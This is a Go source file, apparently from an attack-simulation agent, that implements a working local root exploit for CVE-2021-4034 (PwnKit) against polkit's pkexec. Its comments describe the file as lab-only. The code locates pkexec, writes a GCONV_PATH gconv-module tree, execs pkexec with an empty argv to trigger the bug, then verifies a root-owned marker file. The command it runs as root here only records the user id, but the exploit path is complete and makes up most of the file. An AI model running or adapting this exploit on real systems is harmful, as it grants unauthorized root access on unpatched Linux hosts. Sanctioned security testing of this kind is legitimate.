//go:build linux

package agent

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"syscall"
	"time"
)

func pwnKitError(code, msg string) (string, string, json.RawMessage) {
	out, _ := json.Marshal(map[string]any{"cve": "CVE-2021-4034", "harness": "builtin-pwnkit-gconv-path", "error": msg, "code": code})
	return "error", code, out
}

// runPwnKitHarness performs the real CVE-2021-4034 (PwnKit) exploit against
// the local polkit pkexec:
//
//  1. create a temp dir containing "GCONV_PATH=." with gconv-modules and the
//     embedded pwnkit.so gconv module;
//  2. execve("/usr/bin/pkexec", argv=[], env) so argc==0 - vulnerable pkexec
//     reads envp[0] ("pwnkit") as argv[1] and later re-executes itself with
//     attacker-controlled arguments while still euid 0;
//  3. the re-exec loads our gconv module via PATH=GCONV_PATH=. / CHARSET=PWNKIT;
//     its constructor sets uid/gid 0 and runs ATOMIC_PWNKIT_CMD as root.
//
// Success is reported only when a marker file written by the root command is
// owned by UID 0 and contains uid=0(root). Lab-only, gated by EnablePrivescRun.
func runPwnKitHarness(ctx context.Context) (string, string, json.RawMessage) {
	so := pwnkitSO()
	if so == nil || (runtime.GOARCH != "amd64" && runtime.GOARCH != "arm64") {
		return pwnKitError("ERR_LAB_HARNESS_REQUIRED", "built-in PwnKit harness supports linux/amd64 and linux/arm64 only")
	}
	if os.Geteuid() == 0 {
		return pwnKitError("ERR_HARNESS_FAILED", "agent is already root; refusing to claim PwnKit privilege escalation")
	}
	pkexecPath := ""
	for _, p := range []string{"/usr/bin/pkexec", "/bin/pkexec", "/usr/local/bin/pkexec"} {
		if st, err := os.Stat(p); err == nil && st.Mode().IsRegular() {
			pkexecPath = p
			break
		}
	}
	if pkexecPath == "" {
		return pwnKitError("ERR_LAB_HARNESS_REQUIRED", "pkexec not found (polkit is not installed on this host)")
	}
	base, err := os.MkdirTemp("/tmp", "atomic-pwnkit-")
	if err != nil {
		return pwnKitError("ERR_HARNESS_FAILED", "cannot create lab dir: "+err.Error())
	}
	defer os.RemoveAll(base)
	_ = os.Chmod(base, 0o700)
	workDir, err := preparePwnKitTree(base, so)
	if err != nil {
		return pwnKitError("ERR_HARNESS_FAILED", "cannot write gconv module tree: "+err.Error())
	}
	marker := filepath.Join(base, "pwned")
	cmd := fmt.Sprintf("echo ATOMIC_PWNKIT_OK; id; id -u > %s 2>&1; id >> %s 2>&1", shellQuoteSingle(marker), shellQuoteSingle(marker))
	_ = os.Remove(marker)

	outFile, err := os.CreateTemp("", "atomic-pwnkit-out-*.log")
	if err != nil {
		return pwnKitError("ERR_HARNESS_FAILED", "cannot create output file: "+err.Error())
	}
	outName := outFile.Name()
	defer os.Remove(outName)
	defer outFile.Close()
	devNull, err := os.Open(os.DevNull)
	if err != nil {
		return pwnKitError("ERR_HARNESS_FAILED", "cannot open /dev/null: "+err.Error())
	}
	// argc==0: pass an EMPTY argv slice. This is the PwnKit trigger.
	pid, err := syscall.ForkExec(pkexecPath, []string{}, &syscall.ProcAttr{
		Dir:   workDir,
		Env:   pwnkitEnvOrdered(cmd),
		Files: []uintptr{devNull.Fd(), outFile.Fd(), outFile.Fd()},
	})
	_ = devNull.Close()
	if err != nil {
		return pwnKitError("ERR_HARNESS_FAILED", "fork/exec pkexec failed: "+err.Error())
	}
	waitCh := make(chan struct{})
	go func() {
		var ws syscall.WaitStatus
		_, _ = syscall.Wait4(pid, &ws, 0, nil)
		close(waitCh)
	}()
	select {
	case <-waitCh:
	case <-time.After(20 * time.Second):
		_ = syscall.Kill(pid, syscall.SIGKILL)
		<-waitCh
		return pwnKitError("ERR_TIMEOUT", "pkexec exploit attempt timed out")
	case <-ctx.Done():
		_ = syscall.Kill(pid, syscall.SIGKILL)
		<-waitCh
		return pwnKitError("ERR_TIMEOUT", "pkexec exploit attempt cancelled: "+ctx.Err().Error())
	}
	output := readFileLimited(outName, 64<<10)
	trimmed := strings.TrimSpace(output)
	if info, serr := os.Stat(marker); serr == nil {
		st, ok := info.Sys().(*syscall.Stat_t)
		data, _ := os.ReadFile(marker)
		if ok && st.Uid == 0 && strings.Contains(string(data), "uid=0(root)") {
			result, _ := json.Marshal(map[string]any{
				"cve": "CVE-2021-4034", "harness": "builtin-pwnkit-gconv-path", "exit_code": 0,
				"pkexec": pkexecPath, "marker_uid": 0, "output": trimmed,
				"note": "PwnKit GCONV_PATH exploit executed ATOMIC_PWNKIT_CMD as uid 0; root-owned marker verified",
			})
			return "ok", "", result
		}
	}
	detail := "PwnKit exploit attempt did not produce a root-owned marker (target likely patched, pkexec not installed setuid, or GCONV module loading blocked)"
	if trimmed != "" {
		detail += "; pkexec output: " + truncateForLog(trimmed, 200)
	}
	return pwnKitError("ERR_HARNESS_FAILED", detail)
}

func shellQuoteSingle(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func readFileLimited(path string, limit int64) string {
	f, err := os.Open(path)
	if err != nil {
		return ""
	}
	defer f.Close()
	buf := make([]byte, limit)
	n, _ := f.Read(buf)
	return string(buf[:n])
}
